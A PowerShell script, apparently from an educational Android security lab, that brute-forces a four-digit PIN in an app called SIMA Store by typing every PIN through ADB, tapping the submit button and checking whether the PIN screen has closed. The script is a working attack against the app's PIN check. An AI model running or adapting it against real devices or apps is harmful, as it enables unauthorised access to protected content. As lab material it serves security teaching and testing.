# SIMA Store — M3: PIN brute-force through Android UI using ADB only.
# Educational lab. Run from Windows PowerShell in Android SDK platform-tools.
# Does not patch APK, read SQLite, use M4, or modify the PIN verifier.
# Before running: log in as a demo user, enter Library > View Key > Verify PIN.
# Re-identify Continue button with uiautomator dump if the display changes.

$ErrorActionPreference = "Stop"
$adb = ".\adb.exe"

# Tested on one emulator: btnPinSubmit bounds [53,1025][1027,1151].
# Change these if your UI dimensions differ.
$x = 540
$y = 1088

# Full unbiased range: no assumption about which PIN is configured.
for ($i = 0; $i -le 9999; $i++) {
    $pin = "{0:D4}" -f $i
    Write-Host "Probando PIN: $pin"

    & $adb shell input text $pin
    if ($LASTEXITCODE -ne 0) { throw "ADB failed to type PIN $pin" }

    & $adb shell input tap $x $y
    if ($LASTEXITCODE -ne 0) { throw "ADB failed to tap Continue" }

    Start-Sleep -Milliseconds 200

    $activity = (& $adb shell dumpsys activity activities |
        Select-String "mResumedActivity|topResumedActivity") -join " "

    if ($activity -notmatch "PinActivity") {
        Write-Host "Posible PIN encontrado: $pin"
        Write-Host "Comprueba visualmente que se abrió ActivationKeyActivity."
        break
    }
}

# Important: activity transition is an indication, not proof by itself:
# a crash or navigation may also change the resumed Activity.
# The full-range loop is the reproducible method, not a claim that all
# 10,000 combinations were actually executed in the recorded test.
